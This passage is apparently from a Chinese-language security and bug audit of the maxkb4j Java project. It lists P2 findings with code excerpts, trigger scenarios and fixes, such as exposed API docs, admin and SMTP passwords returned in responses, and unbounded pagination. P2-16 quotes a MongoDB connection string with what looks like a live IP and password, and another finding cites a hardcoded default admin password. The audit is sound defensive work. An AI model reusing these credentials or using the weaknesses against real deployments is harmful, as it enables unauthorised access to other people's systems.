**为什么是 bug**：只按长度截取第 7 位之后的内容。任何长度 ≥ 9 的 `Authorization` 头（哪怕是 `Basic xxxxxxx`）都会被当作 token 交给下游解析。

**修复建议**：先校验 `authorization.startsWith("Bearer ")`。

**置信度**：高

---

### P2-4 0 字节文件被当作 404

**位置**：`maxkb4j-service/maxkb4j-oss/src/main/java/com/maxkb4j/oss/service/MongoFileService.java:94` 与 `:110`

```java
if (file == null || file.getLength() <= 0) {   // ← 合法空文件也被判为不存在
```

**为什么是 bug**：`getLength() <= 0` 把合法的 0 字节文件一并判为 404。`storeFile(byte[], ...)` 等入口可以产生 0 字节记录，上传成功但下载 404。

**修复建议**：条件改为 `file == null || file.getLength() < 0`。

**置信度**：高

---

### P2-5 `downloadFile` 先写响应头再可能改为 404

**位置**：`MongoFileService.java:118-125`

**为什么是 bug**：`configureHeaders`（第 118 行）已 `setContentLengthLong(length)`；随后若 `getStream` 返回 null（GridFS chunk 缺失），第 123 行把状态改为 404 且不写 body。容器仍按 `Content-Length: N` 发头，客户端收到长度不匹配的截断响应而非干净的 404。

**修复建议**：先取流、成功后再调用 `configureHeaders`。

**置信度**：中

---

### P2-6 上传校验仅看扩展名，白名单含 `svg` / `html`

**位置**：`maxkb4j-service/maxkb4j-oss/src/main/java/com/maxkb4j/oss/support/UploadValidator.java:23-32,39-59`

**为什么是 bug**：只校验文件名后缀，不做魔数/内容嗅探；`svg` 与 `html` 本身就在白名单内。`.html` 因 `isPreviewAble` 返回 `false` 会被强制 `attachment` 下载，风险被兜住；但 `svg` 在 **P0-2** 的绕过下会以 `inline` 渲染——这是 P0-2 可利用的第二个必要条件。

**修复建议**：把 `svg`、`html` 从白名单移除，或对图片类增加魔数校验。

**置信度**：高

---

### P2-7 分页插件未设置 `maxLimit`

**位置**：`maxkb4j-start/src/main/java/com/maxkb4j/start/config/MybatisPlusConfig.java:24-31`

```java
interceptor.addInnerInterceptor(new PaginationInnerInterceptor(DbType.POSTGRE_SQL));
// 全项目无任何 setMaxLimit 调用
```

**为什么是 bug**：`PaginationInnerInterceptor` 的 `maxLimit` 默认为 -1（不限制）。已登录用户传 `pageSize=10000000` 即可一次性拉取整表，既是数据导出通道也是内存放大攻击面。

**修复建议**：`new PaginationInnerInterceptor(DbType.POSTGRE_SQL).setMaxLimit(500L)`。

**置信度**：高

---

### P2-8 Knife4j / springdoc 接口文档在生产环境无鉴权暴露

**位置**：`maxkb4j-start/src/main/java/com/maxkb4j/start/config/Knife4jConfiguration.java:14-15`

**为什么是 bug**：类上只有 `@Configuration`，没有 `@ConditionalOnProperty` / `@Profile`；三个 profile 的 yml 里也都没有 `springdoc.api-docs.enabled: false`。因此 prod 下 `/doc.html`、`/v3/api-docs`、`/swagger-ui/**` 全部可匿名访问。`SpaForwardFilter.java:63-65` 还专门把这几个路径从 SPA 转发中排除、确保其可达。

**修复建议**：加 `@ConditionalOnProperty(name = "springdoc.api-docs.enabled", havingValue = "true")`，并在 prod 的 yml 中关闭。

**置信度**：高

---

### P2-9 `StartedListener` 忽略 `saveOrUpdate` 返回值，RSA 密钥对可能不落库

**位置**：`maxkb4j-start/src/main/java/com/maxkb4j/start/listener/StartedListener.java:49-62`

```java
systemSettingService.saveOrUpdate(meta, SettingType.KEY);   // ← boolean 返回值被丢弃
systemSettingStore.put(SettingType.KEY.getType(), meta);
```

**为什么是 bug**：`SystemSettingService.saveOrUpdate` 返回 `boolean`，返回 `false` 时不抛异常。此时内存里的 `systemSettingStore` 有 KEY，但数据库没有；应用正常运行。下次重启时仍不含 KEY → **重新生成一对全新的 RSA 密钥**，用旧公钥加密的存量数据（模型凭据等）将永久无法解密。

同一仓库里 `JwtSecretInitializer.java:40-42` 对同样的调用做了 `if (!saveOrUpdate(...)) throw`，说明这里确实是遗漏。

**修复建议**：与 `JwtSecretInitializer` 保持一致，失败即抛异常。

**置信度**：中（需 `saveOrUpdate` 静默返回 false；代码缺陷本身确定）

---

### P2-10 JWT 密钥初始化晚于 Web 端口开放

**位置**：`StartedListener.java:42-68`（关键行 `:66`）

**为什么是 bug**：`ApplicationStartedEvent` 在 `refreshContext()` **之后**发布，而 Undertow 的 `WebServerStartStopLifecycle` 在 `refreshContext()` 期间就已打开 8080 端口。此时 `sa-token.jwt-secret-key` 为空（`application.yml:58` 默认 `${SA_TOKEN_JWT_SECRET_KEY:}`），`jwtSecretInitializer.initialize()` 尚未执行。窗口内到达的请求只要触发 Sa-Token JWT 签发/校验就会抛异常；`SystemSettingStore` 也还是空的。

首次启动时该窗口前面还有 `createDefaultAdminUser()`（BCrypt）、RSA 密钥对生成与两次 DB 写，可达数百毫秒到数秒。

**修复建议**：把密钥初始化与系统设置装载移到 `SmartInitializingSingleton` / `@PostConstruct`，或用 `ApplicationContextInitializer` 在 refresh 前完成。

**置信度**：中高

---

### P2-11 `FlywayRepairConfig` 的 repair 时机错误，自愈路径在代码上不成立

**位置**：`maxkb4j-start/src/main/java/com/maxkb4j/start/config/FlywayRepairConfig.java:11-22`

**为什么是 bug**：`CommandLineRunner` 在 `refreshContext()` **成功后**才由 `SpringApplication.callRunners()` 调用；而 Flyway 的 `migrate()`（含 `validate-on-migrate: true` 的 checksum 校验）由 `FlywayMigrationInitializer` 在 `refreshContext()` 期间执行。`application.yml:37-39` 注释描述的场景——「旧库升级出现 checksum 不一致，需先执行 repair 再启动」——此时 `migrate()` 抛 `FlywayValidateException` → `refresh()` 失败 → 应用直接退出，**`flywayRepair` 这个 runner 一次都不会被执行**。

（该类带 `@Profile("dev")`，因此只影响开发环境。）

**修复建议**：改为 `FlywayMigrationStrategy` Bean，在迁移前执行 repair。

**置信度**：高

---

### P2-12 `AbsToolExecutor.removeTrailingComma` 的正则会误伤字符串字面量

**位置**：`maxkb4j-service-api/maxkb4j-tool-api/src/main/java/com/maxkb4j/tool/executor/AbsToolExecutor.java:24,41-48`

```java
private static final Pattern TRAILING_COMMA_PATTERN = Pattern.compile(",(\\s*[}\\]])");
```

**为什么是 bug**：正则未区分字符串内外。`{"a":"x, }"}` 会被改成 `{"a":"x}"}`，破坏合法内容。该方法仅在 `argumentsAsMap` 首次解析失败后的兜底路径中调用，因此输入本身已非法，实际影响有限。

**修复建议**：改用支持尾逗号的 JSON 解析器，删除该正则兜底。

**置信度**：中

---

### P2-13 `ChatResponse.getAnswer()` 缺少 null 保护（同类的 `getAnswerTextList()` 有）

**位置**：`maxkb4j-service-api/maxkb4j-application-api/src/main/java/com/maxkb4j/application/dto/ChatResponse.java:64-66`（对比 `:23-27`）

**为什么是 bug**：同一类的两个取值方法保护策略不一致，`answers == null` 时 `getAnswer()` 抛 NPE。当前 6 处生产构造点均传入非 null，故不可达；但 `ChatResponse` 只有全参构造器，新增构造点极易踩中。

**修复建议**：与 `getAnswerTextList()` 保持一致，加判空返回 `""`。

**置信度**：高（代码）／低（当前可达性）

---

### P2-14 `TextInputField` 的 `Boolean` 传入 `boolean` 形参存在拆箱 NPE

**位置**：`maxkb4j-service-api/maxkb4j-model-api/src/main/java/com/maxkb4j/model/form/TextInputField.java:13-14`

**为什么是 bug**：形参类型与父类 `BaseField.java:19` 的 `boolean required` 不一致，`required` 为 null 时在父类构造器入口拆箱抛 NPE。当前 4 个调用点全部传字面量，故不可达。

**修复建议**：把形参改为 `boolean`。

**置信度**：高

---

### P2-15 `doc-ling.enabled` 绑定的环境变量名与属性名不符

**位置**：`maxkb4j-start/src/main/resources/application.yml:113-114`

```yaml
doc-ling:
  enabled: ${MINERU_ENABLED:false}
```

**为什么是 bug**：属性名是 `doc-ling.*`，绑定的却是历史遗留的 `MINERU_ENABLED`。运维按命名惯例设置 `DOC_LING_ENABLED=true` 不会生效，且无任何日志提示。

**修复建议**：改为 `${DOC_LING_ENABLED:false}`。

**置信度**：高

---

### P2-16 `application-test.yml` 的 Mongo URI 用户名被写成 IP 地址

**位置**：`maxkb4j-start/src/main/resources/application-test.yml:2-9`

```yaml
uri: mongodb://43.143.235.194:ycn4NRhjN2@43.143.235.194:27017/MaxKB4j?authSource=admin
```

**为什么是 bug**：URI 的用户名位置填的是 IP `43.143.235.194`（应为 `tarzan_mongo` 一类的真实账号），该配置下 MongoDB 认证必然失败，test profile 无法启动。

**修复建议**：修正用户名；顺带按 P0-3 改为环境变量占位。

**置信度**：高

---

### P2-17 `GET /user_manage/password` 明文返回默认管理员口令

**位置**：`maxkb4j-service/maxkb4j-system/src/main/java/com/maxkb4j/system/controller/UserManageController.java:52-56`

```java
@SaCheckRole(type = LoginType.ADMIN, value = RoleConst.ADMIN)
@GetMapping("/user_manage/password")
public R<Map<String, String>> password() {
    return R.data(Map.of("password", systemProperties.getDefaultPassword()));
}
```

**为什么是 bug**：该接口把 `SYSTEM_DEFAULT_PASSWORD`（初始管理员口令）明文返回给前端。`UserServiceImpl.createDefaultAdminUser` 已经做了大量工作把这个口令写进权限受限的本地文件（`rw-------`）并避免进日志，说明项目明确认为它是敏感值；但这个接口把它通过 HTTP 响应直接吐出。

**触发场景**：任何 ADMIN 角色的浏览器历史、代理日志、前端埋点都会留存该口令；若该口令未被修改，即等于管理员账号本身（配合 P0-3 的硬编码默认值 `tarzan@123456` 风险更高）。

**修复建议**：删除该接口，或仅返回布尔值表示「是否仍为默认口令」（参照 `getUserProfileById` 的 `isEditPassword` 做法）。

**置信度**：高

---

### P2-18 权限更新接口传空数组时生成 `IN ()` 非法 SQL

**位置**：`maxkb4j-service/maxkb4j-system/src/main/java/com/maxkb4j/system/service/impl/UserResourcePermissionServiceImpl.java:182`（`userPermissionUpdate`）、`:201`（`resourcePermissionUpdate`）

```java
List<String> targetIds = list.stream().map(UserPermissionUpdateVO::getTargetId).toList();
this.remove(Wrappers.<UserResourcePermissionEntity>lambdaUpdate()
        .eq(UserResourcePermissionEntity::getUserId, userId)
        .eq(UserResourcePermissionEntity::getAuthTargetType, resourceType)
        .in(UserResourcePermissionEntity::getTargetId, targetIds));   // ← targetIds 为空时生成 IN ()
```

**为什么是 bug**：MyBatis-Plus 的 `in(column, emptyCollection)` 会生成 `IN ()`，PostgreSQL 报语法错误。另外 `list` 为 null 时第 181 行 `list.stream()` 先 NPE。

**触发场景**：管理员在权限配置页把某个用户的所有资源授权取消勾选，前端提交 `[]` → SQL 语法异常 → 500，权限清理失败。

**修复建议**：`list` 为空时跳过 `remove`（或直接 return），`list` 为 null 时抛业务异常。

**置信度**：高

---

### P2-19 `OpenAiImageModelParams` 的 7 个尺寸选项全部非法

**位置**：`maxkb4j-service/maxkb4j-model/src/main/java/com/maxkb4j/model/integration/image/OpenAiImageModelParams.java:26-36`

```java
return Map.of(
        "1280x1280", "1280x1280",
        "1568×1056", "1568×1056",     // ← U+00D7 乘号，不是 ASCII x
        "1056×1568", "1056×1568",
        ...);
```

**为什么是 bug**：除第一项外全部使用 Unicode `×`（U+00D7）而非 ASCII `x`；且这些尺寸都不是 OpenAI `dall-e-2` / `dall-e-3` 的合法值（合法值为 `256x256` / `512x512` / `1024x1024` / `1792x1024` / `1024x1792`）——包括 `1280x1280` 在内 7 个选项全部非法。`OpenAiModelProvider.getImageModelParamsForm()` 被 Kimi / MinMax / Tencent / XunFei / ZhiPu / SiliconFlow 等全部继承，`SiliconFlowImageModel.buildBaseParams` 又把这个值原样塞进 `image_size`。

**触发场景**：用户在任一 OpenAI 兼容供应商下选择任一尺寸生成图片 → 上游返回 400 invalid size。

**修复建议**：统一改为 ASCII `x` 并按供应商拆分合法尺寸表。

**置信度**：高

---

### P2-20 `ModelProviderRegistry.get()` 对空 provider 抛异常，Controller 的空列表分支永远走不到

**位置**：`maxkb4j-service/maxkb4j-model/src/main/java/com/maxkb4j/model/registry/ModelProviderRegistry.java:34-37` + `controller/ProviderController.java:51,64,74,88`

```java
public AbsModelProvider get(String provider) {
    if (provider == null || provider.isEmpty()) {
        throw new IllegalArgumentException("Provider name cannot be null or empty.");
    }
```

**为什么是 bug**：4 个 Controller 方法的意图是「provider 非法就返回空列表」（`if (modelProvider == null) return R.data(List.of());`），但 `registry.get()` 对 null/空串直接抛 `IllegalArgumentException`，null 分支永远走不到。

**触发场景**：`GET /admin/api/provider/model_list`（不带 `provider`）→ 500 而非 `[]`。前端在供应商未选中时刷新页面即触发。

**修复建议**：`get()` 对 null/空串返回 `null`，或 Controller 侧先判空。

**置信度**：高

---

### P2-21 `extractDefaultModelParams` 遇到非对象元素直接 NPE

**位置**：`maxkb4j-service/maxkb4j-model/src/main/java/com/maxkb4j/model/service/impl/ModelServiceImpl.java:128-131`

```java
for (int i = 0; i < modelParamsForm.size(); i++) {
    JSONObject paramConfig = modelParamsForm.getJSONObject(i);   // 非对象元素返回 null
    String field = paramConfig.getString(ParamKey.FIELD);         // ← 立刻解引用
```

**为什么是 bug**：`JSONArray.getJSONObject(i)` 对非对象元素（数字、字符串、null）返回 `null`。该方法的入参直接来自客户端：`ModelController.updateModelParamsForm` 接收任意 `@RequestBody JSONArray paramsForm`，无任何元素校验。

**触发场景**：`PUT /admin/api/workspace/default/model/{id}/model_params_form` 提交 `[1,2,3]` → NPE → 500。

**修复建议**：第 129 行后加 `if (paramConfig == null) continue;`。

**置信度**：高

---

### P2-22 `OpenAiClientHolder` 静态缓存无界、键含明文密钥、客户端永不关闭

**位置**：`maxkb4j-service/maxkb4j-model/src/main/java/com/maxkb4j/model/integration/common/OpenAiClientHolder.java:21,26-32`

```java
private static final Map<String, OpenAIClient> CLIENT_CACHE = new ConcurrentHashMap<>();

public static OpenAIClient getOrCreate(ModelCredential credential) {
    String cacheKey = credential.getBaseUrl() + FileToken.CACHE_KEY_SEPARATOR + credential.getApiKey();
    return CLIENT_CACHE.computeIfAbsent(cacheKey, key -> OpenAIOkHttpClient.builder()
            .baseUrl(credential.getBaseUrl()).apiKey(credential.getApiKey()).build());
}
```

**为什么是 bug**：三个问题叠加——(a) 缓存永不淘汰、永不 `close()`，每个 `OpenAIOkHttpClient` 持有独立的 OkHttp 连接池与 dispatcher 线程池，用户每改一次 API Key 就永久泄漏一份；(b) 缓存键是明文 API Key 拼成的字符串，常驻堆内存，任何 heap dump 都能直接读出全部密钥；(c) `baseUrl` 为空时 `OpenAIOkHttpClient.builder().baseUrl(null)` 构造失败。

**修复建议**：改用有界 Caffeine 缓存并对 key 做 SHA-256 摘要，baseUrl 走 provider 默认值兜底。

**置信度**：高

---

### P2-23 邮件端口配置缺失时拆箱 NPE

**位置**：`maxkb4j-service/maxkb4j-system/src/main/java/com/maxkb4j/system/service/MailConfigService.java:32-33`

```java
mailSender.setHost(meta.getString("email_host"));
mailSender.setPort(meta.getInteger("email_port"));   // ← getInteger 返回 null，setPort(int) 拆箱 NPE
```

**为什么是 bug**：`JSONObject.getInteger` 在 key 不存在或值非数字时返回 `null`，而 `JavaMailSenderImpl.setPort(int)` 是基本类型形参。

**触发场景**：`PUT /admin/api/email_setting` 提交不含 `email_port` 的 meta（`SystemSettingController` 无任何字段校验），随后测试连接或触发任意发信 → NPE，异常信息与邮件配置无关。

**修复建议**：`setPort(meta.getIntValue("email_port"))` 或先判空并给出明确校验错误。

**置信度**：高

---

### P2-24 邮件发送频控存在 check-then-act 竞态

**位置**：`maxkb4j-service/maxkb4j-system/src/main/java/com/maxkb4j/system/cache/AuthCodeCache.java:66-82`

**为什么是 bug**：`canSend` 与 `recordSend` 是两次独立的缓存读写，中间没有任何原子性保证。

**触发场景**：并发发起 20 个 `POST /admin/api/user/send_email`，全部在 `recordSend` 生效前通过 `canSend` 检查 → 60 秒内对同一地址发出 20 封邮件，绕过频控。与 **P1-18**（无鉴权发信）叠加后放大效果明显。

**修复建议**：用 `sendTimestampCache.asMap().putIfAbsent(email, now)` 或 Caffeine 的 `get(key, k -> ...)` 做原子判定。

**置信度**：高

---

### P2-25 邮件设置接口原样返回 SMTP 密码

**位置**：`maxkb4j-service/maxkb4j-system/src/main/java/com/maxkb4j/system/controller/SystemSettingController.java:40-46`

**为什么是 bug**：`getSettingMeta` 返回的是数据库里的完整 meta，其中包含 `email_host_password`（`MailConfigService.java:35` 读取的同一个字段）。

**触发场景**：管理员打开邮件设置页，SMTP 账号密码明文出现在响应体里，会被浏览器缓存、代理日志与前端状态管理库留存。

**修复建议**：返回前对 `email_host_password` 做脱敏或直接移除该字段。

**置信度**：中高

---

### P2-26 管理员可把自己或最后一个管理员降级 / 停用，系统失去管理入口

**位置**：`controller/UserManageController.java:58-64` + `dto/UserUpdateDTO.java` + `service/impl/UserServiceImpl.java:227-236`

**为什么是 bug**：`deleteUserById` 对 ADMIN 角色有 `user.delete.admin.forbidden` 保护，但 `updateUser` 没有任何等价保护，`role` 与 `isActive` 完全由客户端指定。

**触发场景**：管理员把自己的 `role` 改成 `USER` 或 `isActive` 改成 `false` → `StpInterfaceImpl.getRoleList` 立即按新角色返回 → 所有 `@SaCheckRole(ADMIN)` 接口对全系统拒绝 → 只能直连数据库修复。

**修复建议**：`updateUser` 中增加「不得修改 ADMIN 角色用户、不得停用最后一个 ADMIN」的守卫，与 `deleteUserById` 保持一致。

**置信度**：中高

---

### P2-27 更新模型时用旧供应商 + 旧参数表校验新模型类型

**位置**：`maxkb4j-service/maxkb4j-model/src/main/java/com/maxkb4j/model/service/impl/ModelServiceImpl.java:162,166,167`

```java
AbsModelProvider modelProvider = providerRegistry.get(entity.getProvider());   // 旧 provider
JSONObject params = extractDefaultModelParams(entity.getModelParamsForm());    // 旧参数表
modelProvider.modelIsValid(model.getModelType(), model.getModelName(), model.getCredential(), params);
this.updateById(model);
```

**为什么是 bug**：`ModelUpdateDTO` 允许改 `modelType`，但校验用的是数据库里的旧 provider 与旧参数表。

**触发场景**：把一个 OpenAI 供应商的模型从 `LLM` 改成 `TTI` → `modelIsValid` 对 TTI 无分支（见 P2-28）→ 直接落库 → 得到一个供应商根本不支持的模型组合。

**修复建议**：校验通过后追加一次「新 modelType 是否被 provider 支持」的检查（`modelProvider.isSupport(...)`）。

**置信度**：高

---

### P2-28 图像 / 语音模型不做连通性校验却标记为 SUCCESS

**位置**：`provider/AbsModelProvider.java:199-215` + `service/impl/ModelServiceImpl.java:111-114`

**为什么是 bug**：`ModelType` 枚举包含 TTI / TTS / STT，但 `modelIsValid` 只处理 LLM / VISION / EMBEDDING / RERANKER，对这三种类型什么都不做就直接返回，随后 `model.setStatus(ModelStatus.SUCCESS.getKey())` 无条件置成功。

**触发场景**：用户填了一个完全错误的 API Key 创建图像模型 → 保存成功、状态显示「可用」→ 直到真正调用图像生成时才在业务链路上报错，错误信息与「模型配置」无关，排查成本极高。

**修复建议**：为 TTI/TTS/STT 补齐校验分支，或在无法校验时不要把 status 置为 SUCCESS。

**置信度**：中高

---

### P2-29 `CompletableFuture.cancel(true)` 无法中断 LLM 调用，且占用 commonPool

**位置**：`maxkb4j-service/maxkb4j-trigger/src/main/java/com/maxkb4j/trigger/service/TriggerTaskExecutor.java:135-148`

```java
CompletableFuture<ChatResponse> future = CompletableFuture.supplyAsync(
        () -> applicationChatService.chatMessage(chatParams, chatState, null));   // ← 无 Executor 参数
...
} catch (TimeoutException e) {
    future.cancel(true);   // ← CompletableFuture 忽略中断
```

**为什么是 bug**：`CompletableFuture.cancel(true)` 不会向正在执行 `supplyAsync` 的线程传播中断（`AsyncSupply.run` 只检查 `d.result` 状态，忽略 `Thread.interrupt`），而 `chatMessage` 是同步阻塞方法。因此 5 分钟超时后**底层 LLM 请求仍在继续**，持续消耗 token 与连接；反复超时会累积无界后台任务。

同时 `supplyAsync` 无 Executor 参数 → 使用 `ForkJoinPool.commonPool()`。`chatMessage` 是长阻塞 IO，占满 commonPool 后会拖慢全应用所有 `parallelStream()` 与其他 `supplyAsync` 使用方。

**修复建议**：改用项目已有的业务线程池提交，并把 `CompletableFuture` 换成 `ExecutorService.submit` 返回的 `Future` 以便真正取消。

**置信度**：高

---

### P2-30 `scheduleAtFixedRate` + 最长 5 分钟阻塞执行 → 追赶式连续触发与调度饥饿

**位置**：`service/TriggerScheduler.java:155-166` + `service/TriggerTaskExecutor.java:141`

**为什么是 bug**：`TriggerTaskExecutor.execute` 在**调度线程内同步**执行，单个应用任务最长阻塞 5 分钟。

1. `scheduleAtFixedRate` 的语义是「补偿式」：若某次执行耗时超过 period，下一次会**立即**触发。配 1 分钟间隔 + 5 分钟耗时的任务 → 变成几乎无缝的连续执行，无任何冷却。
2. `ThreadPoolTaskScheduler` 池大小固定为 10。10 个慢应用触发器同时到期 → 调度池耗尽，其余所有定时触发器（包括秒级间隔的）被推迟甚至错过。

**修复建议**：`scheduleAtFixedRate` 改为 `scheduleWithFixedDelay`，并把 `TriggerTaskExecutor.execute` 整体提交到独立业务线程池，让调度线程只负责触发。

**置信度**：中高

---

### P2-31 调度副作用在 `@Transactional` 内提前生效，回滚后内存与 DB 不一致

**位置**：`service/impl/EventTriggerServiceImpl.java:143-151`（保存）、`:252-262`（删除）、`:209-216`（批量启停）

```java
@Transactional(rollbackFor = Exception.class)
public void saveTrigger(...) {
    ...
    triggerScheduler.rescheduleTrigger(savedTrigger);   // ← 事务未提交
}
private boolean deleteTriggerInternal(String id) {
    triggerSchedulerProvider.getObject().cancelSchedule(id);  // ← 先取消调度
    this.removeById(id);                                        // ← 之后才删库
```

**为什么是 bug**：调度注册/取消是不可回滚的内存副作用，却发生在提交之前。

**触发场景 A**：删除触发器时 `cancelSchedule` 成功但 `removeById`（或后续 `eventTriggerTaskService.remove`）失败被回滚 → DB 中触发器仍为 active，但调度已被取消 → **该触发器静默停摆直到应用重启**。
**触发场景 B**：`rescheduleTrigger` → `scheduleTrigger` 抛异常（见 P1-24 的 `intervalUnit` 非法）→ 事务回滚，但 `replaceScheduledTask` 可能已注册新调度 → 内存调度与 DB 配置不一致。

**修复建议**：把调度变更改到 `TransactionSynchronizationManager.registerSynchronization(afterCommit)` 中执行。

**置信度**：中高

---

### P2-32 Webhook 在请求线程同步执行任务，调用方超时重试导致重复副作用

**位置**：`controller/WebhookTriggerController.java:98` → `service/TriggerTaskExecutor.java:46-93`

**为什么是 bug**：`execute` 串行遍历全部任务并同步等待，每个应用任务最长 5 分钟；且**无幂等键**。外部系统（GitHub / 飞书等）的 webhook 客户端通常 5~10 秒超时，超时即重试。

**触发场景**：配置了 2 个应用任务的触发器，调用方 10 秒超时 → 重试 3 次 → 同一事件产生 6 次 LLM 调用 + 6 条任务记录。同时持有 token 的攻击者可打满 60 次/分 × 5 分钟的长时间占用请求。

**修复建议**：`execute` 改为异步投递（返回 202），并在入口加基于 `triggerId + 事件指纹` 的幂等去重。

**置信度**：中高

---

### P2-33 `batchActivate` 允许 `isActive` 为 null，写入 NULL 后在 webhook 路径拆箱 NPE

**位置**：`service/impl/EventTriggerServiceImpl.java:176-185,199,206` + `controller/WebhookTriggerController.java:90`

```java
// WebhookTriggerController:90 —— Boolean 拆箱
if (!eventTrigger.getIsActive()) {
```

**为什么是 bug**：`EventTriggerDTO` 与 `EventTriggerEntity` 上**没有任何 JSR-380 校验注解**，`@Valid` 实际不生效。`batchActivate` 把 `isActive` 直接 `set` 进 update wrapper，为 null 时写入 NULL。

**触发场景**：`PUT /trigger/batch_activate` body `{"idList":["<id>"]}`（漏传 `isActive`）→ `is_active` 被置为 NULL → 列表页 `is_active = #{isActive}` 过滤永远匹配不到该行；`TriggerScheduler` 用 `Boolean.TRUE.equals(null)` = false → 调度被静默取消；webhook 路径上 `!eventTrigger.getIsActive()` 拆箱 NPE。

**修复建议**：给 `isActive` 加 `@NotNull`，并在 service 层对 null 显式抛 `ApiException`。

**置信度**：高

**✅ 已修复**：`batchActivate` 两个重载入口先校验 `isActive`，为 null 时抛 `ApiException("common.illegal.argument")`，不再把 NULL 写进 `event_trigger.is_active` / `event_trigger_task.is_active`；`WebhookTriggerController.webhook` 的 `!eventTrigger.getIsActive()` 改为 `!Boolean.TRUE.equals(...)`，历史 NULL 数据按「未启用」返回 `trigger.event.disabled` 而不是 NPE。回归测试见 `maxkb4j-service/maxkb4j-trigger/src/test/java/com/maxkb4j/trigger/service/impl/EventTriggerServiceImplTest.java`（null 拒绝覆盖单 id / id 列表 / 空 id 三条路径）与 `.../controller/WebhookTriggerControllerTest.java`（`is_active` 为 null 与 false 均被拒绝且不触发任务执行；模块全量 16 个用例通过）。

---

### P2-34 定时触发器无分布式锁，多实例部署下重复执行

**位置**：`service/TriggerScheduler.java:37,46-69`

**为什么是 bug**：`scheduledTasks` 是进程内 `ConcurrentHashMap`，`ApplicationRunner` 在**每个实例**启动时全量加载 `trigger_type='SCHEDULED' AND is_active=true` 并各自注册调度；`executeTrigger` 与 `TriggerTaskExecutor` 全程无幂等键、无 DB 行锁、无分布式锁。

**触发场景**：K8s 滚动发布或 2 副本部署 → 每个定时触发器每周期执行 N 次，产生 N 倍 LLM 调用费用与 N 条重复任务记录。另外 `safeReschedule` 的补偿重试任务也未登记进 `scheduledTasks`，编辑/删除触发器时无法取消，可能在 5 分钟后重新「复活」调度。

**修复建议**：引入分布式锁（ShedLock / Redis `SETNX`）包裹 `executeTrigger`，并把补偿重试任务也登记到 `scheduledTasks`。

**置信度**：中（取决于是否多实例部署；单实例则退化为 P3）

---

### P2-35 HTTP 工具配置零校验：`code` 为 null 与 `method` 为 null 均抛 NPE

**位置**
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/executor/HttpRequestExecutor.java:22-23`、`:70`
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/handler/ToolValidationHandler.java:28-30`

```java
// HttpRequestExecutor.java:22-23 —— parseObject(null, Class) 返回 null，下一行直接解引用
ToolHttpRequest tempData = JSONObject.parseObject(code, ToolHttpRequest.class);
List<KeyAndValue> headers = tempData.getHeaders();     // ← NPE
```

```java
// HttpRequestExecutor.java:70 —— method 为 null 时 hutool 内部 NPE
HttpRequest request = HttpUtil.createRequest(data.getMethod(), data.getUrl());
```

**为什么是 bug**

`ToolValidationHandler.validateMcpServerConfig`（`:28-30`）对非 MCP 类型**直接 `return true`**，即 HTTP 工具的配置完全不经过任何校验。fastjson 的 `JSONObject.parseObject(null, Class)` 返回 `null`（已核实），第 23 行立即 NPE。

`method` 为空的情况已在 hutool 字节码中核实：`HttpConnection.setMethod(Method)` 在偏移 70 执行 `method.toString()`，异常表只捕获 `ProtocolException`，`method == null` 直接抛 NPE。

**触发场景**：`POST /tool/debug` 传 `toolType=HTTP` 且不传 `code`；或 tool 表中 HTTP 类型行的 `code` 为空 / 配置 JSON 缺 `method` 字段 → 500 而非可读的参数错误提示。

**修复建议**：`HttpRequestExecutor` 构造器判空后抛业务异常；`method` 为空时默认 `GET`；并在 `ToolValidationHandler` 中为 HTTP 类型补配置校验（`method` 非空且在允许集合内、`url` 为合法 URL）。

**置信度**：高

---

### P2-36 `renderPrompt` 在模板变量缺失时抛异常，可选参数导致工具调用必失败

**位置**：`maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/executor/HttpRequestExecutor.java:113-119`

```java
private String renderPrompt(String prompt, Map<String, Object> variables) {
    if (StringUtils.isNotBlank(prompt)) {
        PromptTemplate promptTemplate = PromptTemplate.from(prompt);
        return promptTemplate.apply(variables).text();     // ← 变量缺失时抛异常
    }
    return "";
}
```

**为什么是 bug**

已对 langchain4j-core 1.22.0 字节码反编译核实，`DefaultPromptTemplateFactory$DefaultTemplate.render` 在替换前先调用 `ensureAllVariablesProvided(variables)`，缺失时抛：

```
39: ldc  "Value for the variable '%s' is missing"
49: invokestatic  Exceptions.illegalArgument(...)
```

`variables` 只由 `argumentsAsMap`（LLLM 传入的 JSON 参数）与 `initParams` 组成，未提供的**可选参数不会有键**。

**触发场景**：工具把非必填字段写进 URL / header / body 模板（如 `{{pageSize}}`），LLM 判断该参数无需提供 → 整个工具调用抛 `IllegalArgumentException` 失败，而不是把占位符替换为空串。这类工具在配置界面上完全正常，只在运行时随机失败。

**修复建议**：调用 `apply` 前先提取模板中出现的所有变量名，为 `variables` 中缺失的键补 `""` 默认值。

**✅ 已修复**：`renderPrompt` 改为按与 `DefaultPromptTemplateFactory` 完全相同的占位符规则（`\{\{\s*(.+?)\s*\}\}`，捕获组 `trim()`，替换值经 `Matcher.quoteReplacement` 转义）自行替换，不再调用 `PromptTemplate.apply`，缺失或值为 `null` 的变量一律渲染为空串。修复过程中实测发现补空串仍不够：`Prompt.from` 对渲染结果为空串同样抛 `IllegalArgumentException: text cannot be null or blank`（如 header 值只写了一个可选占位符 `{{traceId}}`），因此改为完全绕开 `PromptTemplate` 的校验。回归测试见 `maxkb4j-service/maxkb4j-tool/src/test/java/com/maxkb4j/tool/executor/HttpRequestExecutorTest.java`（7 个用例，含本地 HTTP 服务端到端验证可选参数缺失时请求正常发出；模块全量 102 个用例通过）。

**置信度**：高

---

### P2-37 `McpClientExecutor` 只取 `mcpServers` 第一个 key，多服务器配置下调用错服务器

**位置**
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/util/McpToolUtil.java:154-162`
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/executor/McpClientExecutor.java:24`

```java
// McpToolUtil.java:154-157
public static McpClient getMcpClient(JSONObject mcpServers) {
    Optional<String> keyOpt = mcpServers.keySet().stream().findFirst();   // ← 只取第一个
    if (keyOpt.isPresent()) {
        String key = keyOpt.get();
        JSONObject serverConfig = mcpServers.getJSONObject(key);
        return getOrCreateClient(key, serverConfig);
```

**为什么是 bug**

`ToolValidationHandler.validateMcpServerConfig`（`:38-64`）与 `McpToolUtil.getToolVos` / `getTools` / `forEachServerClient` 都按**多服务器**设计（遍历所有 key），但工作流 MCP 节点走的 `McpClientExecutor` → `getMcpClient` 硬取第一个 key。

